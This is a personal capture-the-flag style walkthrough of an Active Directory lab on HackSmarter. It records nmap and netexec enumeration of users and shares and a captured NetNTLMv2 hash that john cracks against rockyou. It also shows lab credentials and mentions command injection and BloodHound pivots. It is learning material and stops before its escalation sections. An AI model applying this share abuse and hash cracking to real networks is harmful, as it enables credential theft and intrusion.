# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/a952a025-4b22-47cd-bd75-d92cf5e524e9/take
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.
![](assets/Pasted%20image%2020270101172024.png)
#### Starting credentals

```
hellyr:H3lenaR!2025
```

%%
DOMAIN=lumons.hacksmarter
IP=10.1.39.80
USER=hellyr
PASS='H3lenaR!2025'
%%

## Enumeration 
### Members of Microdata hit my eyes

![](assets/Pasted%20image%2020270101172600.png)
### Nmap (10.1.78.105)

```
nmap -p80,135,139,443,445,3389,49669 -sCV  -Pn  -sT  $IP -T4 --min-rate 4000
Starting Nmap 7.99 ( https://nmap.org ) at 2027-01-01 17:26 +0800
Nmap scan report for 10.1.78.105
Host is up (0.30s latency).

PORT      STATE SERVICE       VERSION
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Did not follow redirect to https://intranet.lumons.hacksmarter/
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
443/tcp   open  ssl/https?
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=intranet.lumons.hacksmarter
| Subject Alternative Name: DNS:intranet.lumons.hacksmarter
| Not valid before: 2025-10-09T20:29:11
|_Not valid after:  2030-10-09T20:39:09
| tls-alpn: 
|   h2
|_  http/1.1
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server
| ssl-cert: Subject: commonName=Intranet.lumons.hacksmarter
| Not valid before: 2026-12-31T09:17:56
|_Not valid after:  2027-07-02T09:17:56
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info: 
|   Target_Name: LUMONS
|   NetBIOS_Domain_Name: LUMONS
|   NetBIOS_Computer_Name: INTRANET
|   DNS_Domain_Name: lumons.hacksmarter
|   DNS_Computer_Name: Intranet.lumons.hacksmarter
|   DNS_Tree_Name: lumons.hacksmarter
|   Product_Version: 10.0.26100
|_  System_Time: 2027-01-01T09:27:56+00:00
49669/tcp open  msrpc         Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=1/1%Time=6B377167%P=aarch64-unknown-linux-gnu
SF:%r(TerminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0
SF:\x02\0\0\0");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2027-01-01T09:28:00
|_  start_date: N/A
|_clock-skew: mean: -2s, deviation: 0s, median: -2s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 108.57 seconds

```

### Web : to set up the vhost
![](assets/Pasted%20image%2020270101172750.png)

![](assets/Pasted%20image%2020270101172851.png)

### After login, we can find the Microdata function

![](assets/Pasted%20image%2020270101173656.png)

### USER emulate

```
 nxc smb $IP -u "$USER" -p "$PASS" --users 
SMB         10.1.39.80      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:lumons.hacksmarter) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.39.80      445    DC01             [+] lumons.hacksmarter\hellyr:H3lenaR!2025 
SMB         10.1.39.80      445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.1.39.80      445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
SMB         10.1.39.80      445    DC01             Administrator                 2025-10-11 02:38:37 0       Built-in account for administering the computer/domain                                                                                                                                                    
SMB         10.1.39.80      445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain                                                                                                                                                  
SMB         10.1.39.80      445    DC01             krbtgt                        2025-10-09 18:16:03 0       Key Distribution Center Service Account 
SMB         10.1.39.80      445    DC01             IntranetSvc                   2025-10-09 18:26:06 0        
SMB         10.1.39.80      445    DC01             harmonyc                      2025-10-09 18:34:34 0        
SMB         10.1.39.80      445    DC01             hellye                        2025-10-12 21:17:34 0        
SMB         10.1.39.80      445    DC01             hellyr                        2025-10-09 18:34:34 0        
SMB         10.1.39.80      445    DC01             MarkS                         2025-10-09 18:34:35 0        
SMB         10.1.39.80      445    DC01             PeterK                        2025-10-09 18:34:35 0        
SMB         10.1.39.80      445    DC01             ejones                        2025-11-07 01:30:33 0        
SMB         10.1.39.80      445    DC01             cthomas                       2025-11-07 01:30:28 0        
SMB         10.1.39.80      445    DC01             jlopez                        2025-11-07 01:28:45 0        
SMB         10.1.39.80      445    DC01             rjohnson                      2025-11-07 01:28:51 0        
SMB         10.1.39.80      445    DC01             smiller                       2025-11-07 01:28:56 0        
SMB         10.1.39.80      445    DC01             jmiller                       2025-11-07 01:28:40 0        
SMB         10.1.39.80      445    DC01             llopez                        2025-11-07 01:29:16 0        
SMB         10.1.39.80      445    DC01             emartin                       2025-11-07 01:29:04 0        
SMB         10.1.39.80      445    DC01             jbrown                        2025-11-07 01:30:14 0        
SMB         10.1.39.80      445    DC01             smartinez                     2025-11-07 01:30:21 0        
SMB         10.1.39.80      445    DC01             kgarcia                       2025-11-07 01:29:22 0        
SMB         10.1.39.80      445    DC01             chernandez                    2025-11-07 01:30:02 0        
SMB         10.1.39.80      445    DC01             wlopez                        2025-11-07 01:29:44 0        
SMB         10.1.39.80      445    DC01             tmiller                       2025-11-07 01:29:38 0        
SMB         10.1.39.80      445    DC01             panderson                     2025-11-07 01:29:27 0        
SMB         10.1.39.80      445    DC01             sjackson                      2025-11-07 01:29:32 0        
SMB         10.1.39.80      445    DC01             srodriguez                    2025-11-07 01:30:38 0        
SMB         10.1.39.80      445    DC01             emoore                        2025-11-07 01:29:10 0   
```

#### After a few tries for the domain machine. I didn't find any initial point. Now I try the Intranet machine smb or domain

####

%%
DOMAIN=lumons.hacksmarter
IP=10.1.78.105
USER=hellyr
PASS='H3lenaR!2025'
%%

```
DOMAIN=lumons.hacksmarter
IP=10.1.78.105
USER=hellyr
PASS='H3lenaR!2025'
                                                                                                                                                            
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/Lumons Industries]
└─$ nxc smb $IP -u "$USER" -p "$PASS" --shares
SMB         10.1.78.105     445    INTRANET         [*] Windows 11 / Server 2025 Build 26100 x64 (name:INTRANET) (domain:lumons.hacksmarter) (signing:False) (SMBv1:None)
SMB         10.1.78.105     445    INTRANET         [+] lumons.hacksmarter\hellyr:H3lenaR!2025 
SMB         10.1.78.105     445    INTRANET         [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.1.78.105     445    INTRANET         [*] Enumerated shares
SMB         10.1.78.105     445    INTRANET         Share           Permissions     Remark
SMB         10.1.78.105     445    INTRANET         -----           -----------     ------
SMB         10.1.78.105     445    INTRANET         ADMIN$                          Remote Admin
SMB         10.1.78.105     445    INTRANET         C$                              Default share
SMB         10.1.78.105     445    INTRANET         IPC$            READ            Remote IPC
SMB         10.1.78.105     445    INTRANET         MDRepo          READ,WRITE      
                                                                                                                                                            
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/Lumons Industries]
└─$ 

```


## Initial Access 

#### Exploit the writable

![](assets/Pasted%20image%2020270101201308.png)

```
[SMB] NTLMv2-SSP Client   : 10.1.78.105
[SMB] NTLMv2-SSP Username : LUMONS\harmonyc
[SMB] NTLMv2-SSP Hash     : harmonyc::LUMONS:ed18c84bb78f4837:0842F6BFF6F9468DE6E129DBC4F529B5:010100000000000000755AB92A9ADD011FA7A698726A1BCA0000000002000800460055005700500001001E00570049004E002D00460056004B0035003900310056005A0057004A00450004003400570049004E002D00460056004B0035003900310056005A0057004A0045002E0046005500570050002E004C004F00430041004C000300140046005500570050002E004C004F00430041004C000500140046005500570050002E004C004F00430041004C000700080000755AB92A9ADD0106000400020000000800300030000000000000000000000000300000A9892E50003492EF609F6AC63EE32AED808A80B687324A73628BBBFC738E2CC60A001000000000000000000000000000000000000900260063006900660073002F00310030002E003200300030002E003100350032002E003100330036000000000000000000                                             
```

%%
DOMAIN=lumons.hacksmarter
IP=10.1.78.105
USER=harmonyc
PASS='h@rmony08'
%%

#### Crack

```
john hash_ntlm --wordlist=/usr/share/wordlists/rockyou.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
h@rmony08        (harmonyc)     
1g 0:00:00:02 DONE (2027-01-01 20:13) 0.4807g/s 3780Kp/s 3780Kc/s 3780KC/s hand224fact058..giugno81
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed. 

```

#### From bloodhound, it tells harmonyc is one of the administrator member, So I used it to login the intranet system and found something different.

![](assets/Pasted%20image%2020270101201935.png)

![](assets/Pasted%20image%2020270101201747.png)

#### Command injection

![](assets/Pasted%20image%2020270101202502.png)

#### From BH, we know this account can pivot lots of account 
![](assets/Pasted%20image%2020270101202632.png)

#### And the mark account get ldaps admin prelivege
![](assets/Pasted%20image%2020270101202756.png)

## Post Exploitation 
## Privilege Escalation 

## Flags  

**Try youself**
## Takeaway 

#### Only this kind of file work

![](assets/Pasted%20image%2020270101201230.png)


## References